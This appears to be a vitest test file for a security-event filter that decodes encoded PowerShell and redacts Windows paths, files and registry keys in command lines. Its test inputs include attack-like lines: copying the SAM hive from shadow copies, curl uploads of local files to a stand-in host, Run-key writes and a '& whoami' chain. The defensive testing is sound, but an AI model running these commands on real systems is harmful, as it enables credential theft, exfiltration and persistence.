import { expect, test } from "vitest";
import { whyNotClosed } from "../../src/closed/index.js";
import { filterEvent } from "../../src/filter/index.js";
import {
  FACTS,
  PLACEHOLDER,
  actOf,
  field,
  launch,
  misnumbered,
  same,
  sent,
  shell,
  textOf,
  wrong,
} from "./support.js";

// SPEC-038, aifilter_ac_001: four forms in which a line names a script, a file or a key and that the filter
// did not read. Each with the forms beside it that Windows takes too, and with those that look like it and
// are none. A failure says the case's name and never its line.

const B = "\\";
/** An encoded script as PowerShell takes it. */
const encoded = (script: string): string => Buffer.from(script, "utf16le").toString("base64");
const DATE = encoded("Get-Date");
const [EN, EM] = [0x2013, 0x2014].map((c) => String.fromCharCode(c));
const VOLUME = `${B}${B}?${B}Volume{0a1b2c3d-1111-2222-3333-444455556666}`;
const SHADOW = `${B}${B}?${B}GLOBALROOT${B}Device${B}HarddiskVolumeShadowCopy`;
const REST = `${B}Windows${B}System32${B}config${B}SAM`;
const text = (length: string, kind = "letters"): string =>
  `<text length=${length} kind=${kind} entropy=low>`;
const name = (n: number, length: string, kind = "letters"): string =>
  `<name-${n} length=${length} kind=${kind} random=no>`;
const domain = "<domain tld=.example length=9-16 digits=no>";

type Case = { name: string; line: string; says: string };
const said = (line: string): string => field(textOf(launch(line)), "command_line");
const each = (list: [name: string, line: string, says: string][]): Case[] =>
  list.map(([n, line, says]) => ({ name: n, line, says }));

/** The leads that Windows PowerShell 5.1 takes before a parameter of its own line, and those PowerShell 7 adds. */
const LEADS: [name: string, lead: string][] = [
  ["one hyphen", "-"],
  ["a slash", "/"],
  ["an en dash", EN as string],
  ["an em dash", EM as string],
  ["two hyphens", "--"],
  ["a slash and a hyphen", "/-"],
  ["an en dash and a hyphen", `${EN}-`],
];

test("aifilter_ac_001 (the forms): a script is decoded after each lead that PowerShell takes", () => {
  const cases = LEADS.flatMap(([lead, sign]) =>
    ["e", "ec", "enc", "EncodedCommand"].flatMap((typed) => [
      { name: `${lead}, ${typed}`, line: `pwsh ${sign}${typed} ${DATE}` },
      { name: `${lead}, ${typed}, in quotes`, line: `pwsh -nop ${sign}${typed} "${DATE}"` },
    ]),
  );
  expect(wrong(cases, (c) => field(textOf(launch(c.line)), "decoded") === "Get-Date")).toEqual([]);
  expect(cases).toHaveLength(56);
  // A third script makes the event too long, whatever the lead: the bound is of scripts.
  const three = `pwsh --enc ${DATE} & pwsh /enc ${DATE} & pwsh -enc ${DATE}`;
  expect(filterEvent(launch(three), FACTS)).toEqual({ sent: false, reason: "too_long" });
});

test("aifilter_ac_001 (the forms): what a script holds passes the same filter, after two hyphens too", () => {
  const script = encoded("$password = 'qzsecret'; qzname; Get-Date");
  const { text: whole, map } = sent(launch(`pwsh --EncodedCommand ${script}`));
  expect(whole.includes("qzsecret") || whole.includes("qzname")).toBe(false);
  expect(field(whole, "decoded").includes("Get-Date")).toBe(true);
  expect(map.some((m) => m.field === "decoded" && m.original.includes("qzsecret"))).toBe(true);
  // What looks like the switch and is another, or like a script and is none, is decoded by nobody.
  const none = [
    `pwsh ---enc ${DATE}`,
    `qz.exe --encoding ${DATE}`,
    `qz.exe --e-name ${DATE}`,
    "qz.exe --enc qzqzqzqzqzqz",
  ];
  expect(
    none
      .map((line, k) => (field(textOf(launch(line)), "decoded") === "" ? "" : `case ${k}`))
      .join(""),
  ).toBe("");
});

const PATHS = each([
  ["a shadow copy", `copy ${SHADOW}1${REST} a`, `copy ${SHADOW}1${REST} ${text("1-4")}`],
  [
    "a shadow copy of a number the list lacks",
    `copy ${SHADOW}12${REST} a`,
    `copy ${SHADOW}${name(1, "1-4", "digits")}${REST} ${text("1-4")}`,
  ],
  [
    "a shadow copy in quotes, with a blank in it",
    `copy "${SHADOW}2${B}Program Files${B}q z${B}a.txt"`,
    `copy "${SHADOW}2${B}Program Files${B}${name(1, "1-4")}${B}${name(2, "1-4")}.txt"`,
  ],
  [
    "a shadow copy's profile",
    `copy ${SHADOW}3${B}Users${B}qzperson${B}Desktop${B}a.txt`,
    `copy ${SHADOW}3${B}Users${B}<user-1>${B}Desktop${B}${name(1, "1-4")}.txt`,
  ],
  [
    "a shadow copy by its other names",
    `copy ${B}${B}.${B}HarddiskVolumeShadowCopy1${REST}`,
    `copy ${B}${B}.${B}HarddiskVolumeShadowCopy1${REST}`,
  ],
  [
    "a shadow copy with slashes",
    `copy ${SHADOW.replaceAll(B, "/")}1${REST.replaceAll(B, "/")}`,
    `copy ${SHADOW}1${REST}`,
  ],
  [
    "a volume behind the global root",
    `copy ${B}${B}?${B}GLOBALROOT${B}Device${B}HarddiskVolume3${REST}`,
    `copy %WINDIR%${B}System32${B}config${B}SAM`,
  ],
  [
    "Windows' folder behind the global root",
    `copy ${B}${B}.${B}GLOBALROOT${B}SystemRoot${B}System32${B}config${B}SAM`,
    `copy %WINDIR%${B}System32${B}config${B}SAM`,
  ],
  [
    "a drive behind the global root",
    `copy ${B}${B}?${B}GLOBALROOT${B}??${B}C:${REST}`,
    `copy %WINDIR%${B}System32${B}config${B}SAM`,
  ],
  [
    "another drive behind the global root",
    `copy ${B}${B}?${B}globalroot${B}DosDevices${B}E:${B}q${B}a.txt`,
    `copy <drive-1>${B}${name(1, "1-4")}${B}${name(2, "1-4")}.txt`,
  ],
  ["a volume by its number", `dir ${VOLUME}${B}q`, `dir %VOLUME%${B}${name(1, "1-4")}`],
  [
    "a volume by its number, Windows' folder",
    `dir ${VOLUME}${B}Windows${B}Temp`,
    `dir %WINDIR%${B}Temp`,
  ],
  ["a long path", `dir ${B}${B}?${B}C:${B}Windows${B}Temp`, `dir %WINDIR%${B}Temp`],
  [
    "a long path of the network",
    `dir ${B}${B}?${B}UNC${B}qzserver${B}C$${B}Windows`,
    `dir ${B}${B}<host-2>${B}C$${B}Windows`,
  ],
  [
    "a long path of the network, by the kernel's name",
    `dir ${B}??${B}unc${B}10.1.2.3${B}ADMIN$`,
    `dir ${B}${B}<address-1 private>${B}ADMIN$`,
  ],
  // Of which nothing is known, and so one text, as any other.
  ["a device", `type ${B}${B}.${B}qzdevice`, `type ${text("9-16", "symbols")}`],
  [
    "a pipe",
    `qz.exe ${B}${B}.${B}pipe${B}qzname`,
    `${name(1, "1-4")}.exe ${text("9-16", "symbols")}`,
  ],
  [
    "a kernel's name",
    `type ${B}??${B}qzdevice${B}a.txt`,
    `type ${B}??${B}${name(1, "5-8")}${B}${name(2, "1-4")}.txt`,
  ],
  [
    "the signs with nothing after them",
    `type ${B}${B}?${B} & whoami`,
    `type ${B}${B}?${B} & whoami`,
  ],
]);

const FILES = each([
  [
    "a file after the sign",
    `curl -d @C:${B}qzdir${B}a.csv https://qzhosts.example`,
    `curl -d @C:${B}${name(1, "5-8")}${B}${name(2, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file of a form",
    `curl -F "q=@C:${B}Windows${B}Temp${B}a.csv" https://qzhosts.example`,
    `curl -f "${text("1-4")}=@%WINDIR%${B}Temp${B}${name(1, "1-4")}.csv" https://${domain}`,
  ],
  [
    "a file in quotes after the sign",
    `curl -d @"C:${B}q z${B}a.csv" https://qzhosts.example`,
    `curl -d @"C:${B}${name(1, "1-4")}${B}${name(2, "1-4")}.csv" https://${domain}`,
  ],
  [
    "a file with slashes",
    "curl -d @C:/Windows/Temp/a.csv https://qzhosts.example",
    `curl -d @%WINDIR%${B}Temp${B}${name(1, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file of another drive",
    `curl -d @E:${B}a.csv https://qzhosts.example`,
    `curl -d @<drive-1>${B}${name(1, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file under a variable",
    `curl -d @%TEMP%${B}a.csv https://qzhosts.example`,
    `curl -d @%TEMP%${B}${name(1, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file beside",
    `curl -d @.${B}a.csv https://qzhosts.example`,
    `curl -d @.${B}${name(1, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file above",
    `curl -d @..${B}qzdir${B}a.csv https://qzhosts.example`,
    `curl -d @..${B}${name(1, "5-8")}${B}${name(2, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file in a folder beside",
    `curl -d @qzdir${B}a.csv https://qzhosts.example`,
    `curl -d @${name(1, "5-8")}${B}${name(2, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file of another computer",
    `curl -d @${B}${B}qzserver${B}C$${B}a.csv https://qzhosts.example`,
    `curl -d @${B}${B}<host-2>${B}C$${B}${name(1, "1-4")}.csv https://${domain}`,
  ],
  [
    "a file of a profile",
    `curl -d @C:${B}Users${B}qzperson${B}a.csv https://qzhosts.example`,
    `curl -d @%PROFILE%${B}<user-1>${B}${name(1, "1-4")}.csv https://${domain}`,
  ],
  [
    "a text of a library",
    `qz.exe @%SystemRoot%${B}System32${B}shell32.dll,-217`,
    `${name(1, "1-4")}.exe @%WINDIR%${B}System32${B}shell32.dll,- 217`,
  ],
  [
    "a file's name alone",
    "curl -d @a.csv https://qzhosts.example",
    `curl -d @${name(1, "1-4")}.csv https://${domain}`,
  ],
  // What the sign means elsewhere: a mail, a computer's port, PowerShell's own.
  ["a mail", "qz.exe qzperson@qzhosts.example", `${name(1, "1-4")}.exe <user-1>@${domain}`],
  ["a table and a list", "powershell @{a=1} @(2)", `powershell @{${text("1-4", "symbols")}} @(2)`],
  [
    "PowerShell's splat",
    "powershell Get-Date @qzparts",
    `powershell Get-Date ${text("5-8", "symbols")}`,
  ],
  [
    "a port of WebDAV",
    `dir ${B}${B}qzserver@80${B}DavWWWRoot${B}q`,
    `dir ${B}${B}<host-2>@80${B}DavWWWRoot${B}${name(1, "1-4")}`,
  ],
]);

const RUN = `Microsoft${B}Windows${B}CurrentVersion${B}Run`;
const KEYS = each([
  [
    "a key with slashes",
    "powershell -c sp HKCU:/Software/Microsoft/Windows/CurrentVersion/Run",
    `powershell -c sp HKCU:${B}SOFTWARE${B}${RUN}`,
  ],
  [
    "a key with slashes and no colon",
    "powershell HKLM/Software/Microsoft/Windows/CurrentVersion/Run",
    `powershell HKLM${B}SOFTWARE${B}${RUN}`,
  ],
  [
    "a key by its long name with slashes",
    "powershell Registry::HKEY_CURRENT_USER/Software/Microsoft/Windows/CurrentVersion/Run",
    `powershell Registry::HKEY_CURRENT_USER${B}SOFTWARE${B}${RUN}`,
  ],
  [
    "a key with the two signs",
    `powershell HKCU:${B}Software/Microsoft${B}Windows/CurrentVersion${B}Run`,
    `powershell HKCU:${B}SOFTWARE${B}${RUN}`,
  ],
  [
    "a key with its slashes written twice",
    "powershell HKCU://Software//Microsoft//Windows//CurrentVersion//Run",
    `powershell HKCU:${B}SOFTWARE${B}${RUN}`,
  ],
  [
    "a key with no sign after the colon",
    `powershell HKCU:Software${B}Microsoft${B}Windows${B}CurrentVersion${B}Run`,
    `powershell HKCU:${B}SOFTWARE${B}${RUN}`,
  ],
  [
    "a key by its provider's whole name",
    `powershell Microsoft.PowerShell.Core${B}Registry::HKEY_CURRENT_USER${B}Software${B}${RUN}`,
    `powershell Microsoft.PowerShell.Core${B}${name(1, "5-8")}::HKEY_CURRENT_USER${B}SOFTWARE${B}${RUN}`,
  ],
  [
    "a key with a blank, in quotes",
    "powershell 'HKLM:/Software/Microsoft/Windows NT/CurrentVersion/Winlogon'",
    `powershell 'HKLM:${B}SOFTWARE${B}Microsoft${B}Windows NT${B}CurrentVersion${B}Winlogon'`,
  ],
  [
    "a key nobody knows",
    "powershell HKCU:/Software/qzperson/qzkey",
    `powershell HKCU:${B}SOFTWARE${B}${name(1, "5-8")}${B}${name(2, "5-8")}`,
  ],
  // An address with a hive's name in it is an address, and a name that begins as one is no hive.
  ["an address", "curl https://qzhosts.example/HKLM/Software/Run", `curl https://${domain}/<path>`],
  [
    "a name that begins as a hive",
    `type HKLMX${B}a.txt`,
    `type ${name(1, "5-8")}${B}${name(2, "1-4")}.txt`,
  ],
]);

test("aifilter_ac_001 (the forms): a path behind the kernel's signs reads as the path it is", () => {
  expect(wrong(PATHS, (c) => said(c.line) === c.says)).toEqual([]);
});
test("aifilter_ac_001 (the forms): a file after an `@` reads as a file", () => {
  expect(wrong(FILES, (c) => said(c.line) === c.says)).toEqual([]);
});
test("aifilter_ac_001 (the forms): a key of the registry with slashes reads as a key", () => {
  expect(wrong(KEYS, (c) => said(c.line) === c.says)).toEqual([]);
});

test("aifilter_ac_001 (the forms): every one of them is closed, in a line, a script and a path", () => {
  const all = [...PATHS, ...FILES, ...KEYS];
  const events = all.flatMap((c) => [
    { name: `${c.name}, a line`, event: shell(c.line) },
    { name: `${c.name}, a script`, event: shell(`pwsh --enc ${encoded(c.line)}`) },
    {
      name: `${c.name}, a program's path`,
      event: launch("", { image_file_name: c.line.slice(c.line.indexOf(" ") + 1) }),
    },
  ]);
  const open = wrong(events, ({ event }) => {
    const { text: whole } = sent(event);
    return whyNotClosed(whole) === null && misnumbered(whole) === null;
  });
  expect(open).toEqual([]);
});

test("aifilter_ac_007 (the act): one letter or digit changed in one of the forms is another act", () => {
  const merged: string[] = [];
  let tried = 0;
  for (const c of [...PATHS, ...FILES, ...KEYS]) {
    const act = actOf(shell(c.line));
    for (const [i, x] of [...c.line].entries()) {
      // Which address of a kind it is, the act leaves out.
      if (!/[A-Za-z0-9]/.test(x) || /10\.1\.2\.3/.test(c.line.slice(Math.max(0, i - 7), i + 8)))
        continue;
      const other = /[0-9]/.test(x)
        ? String((Number(x) + 3) % 10)
        : x.toLowerCase() === "q"
          ? "j"
          : "q";
      tried += 1;
      if (actOf(shell(c.line.slice(0, i) + other + c.line.slice(i + 1))) === act)
        merged.push(`${c.name}, character ${i}`);
    }
  }
  expect(merged).toEqual([]);
  expect(tried).toBeGreaterThan(1500);
});

test("aifilter_ac_009 (the way back): the placeholders of the forms stand for what was typed", () => {
  const all = [...PATHS, ...FILES, ...KEYS];
  const wrongly = wrong(all, (c) => {
    const { text: whole, map } = sent(launch(c.line));
    const placed = [...field(whole, "command_line").matchAll(/<[a-z][^<>]*>|%[A-Z]+%/g)].map(
      (m) => m[0],
    );
    const told = map.filter((m) => m.field === "command_line");
    return (
      JSON.stringify(told.map((m) => m.placeholder)) === JSON.stringify(placed) &&
      told.every((m) => m.original !== "" && c.line.includes(m.original))
    );
  });
  expect(wrongly).toEqual([]);
});

test("aifilter_ac_001 (the forms): nobody's name leaves by one of them", () => {
  // The names are words that no list has, so that what is left of the text without its placeholders says none.
  const who = "qzperson";
  const places: Record<string, string> = {
    "a computer behind the kernel's signs": `dir ${B}${B}?${B}UNC${B}${who}${B}C$`,
    "a computer of WebDAV behind them": `dir ${B}${B}?${B}UNC${B}${who}@SSL${B}q`,
    "a folder of a shadow copy": `dir ${SHADOW}1${B}${who}${B}a.txt`,
    "a profile of a shadow copy": `dir ${SHADOW}1${B}Users${B}${who}`,
    "a device": `type ${B}${B}.${B}${who}`,
    "a folder after the sign": `curl -d @${who}${B}a.txt`,
    "a file after the sign": `curl -d @C:${B}${who}.txt`,
    "a computer after the sign": `curl -d @${B}${B}${who}${B}q${B}a.txt`,
    "a key": `powershell HKCU:/Software/${who}/a`,
    "a key with no sign": `powershell HKCU:${who}${B}a`,
    "a SID in a key": "powershell HKU:/S-1-5-21-111-222-333-1001/Software",
    "a script": `pwsh --enc ${encoded(`Get-Date ${who}`)}`,
  };
  const left = Object.entries(places).flatMap(([place, line]) => {
    const whole = textOf(shell(line)).replace(PLACEHOLDER, " ").toLowerCase();
    return whole.includes(who) || whole.includes("111-222") ? [place] : [];
  });
  expect(left).toEqual([]);
  // The event's own user is told as that and as nothing else, in each of the paths.
  for (const line of [
    `dir ${SHADOW}1${B}Users${B}${who}${B}a.txt`,
    `curl -d @C:${B}Users${B}${who}${B}a.txt`,
  ]) {
    const own = textOf(shell(line, { user_name: who }));
    same("the event's own user", /<user-1>/.test(own) && !own.includes(who), true);
  }
});
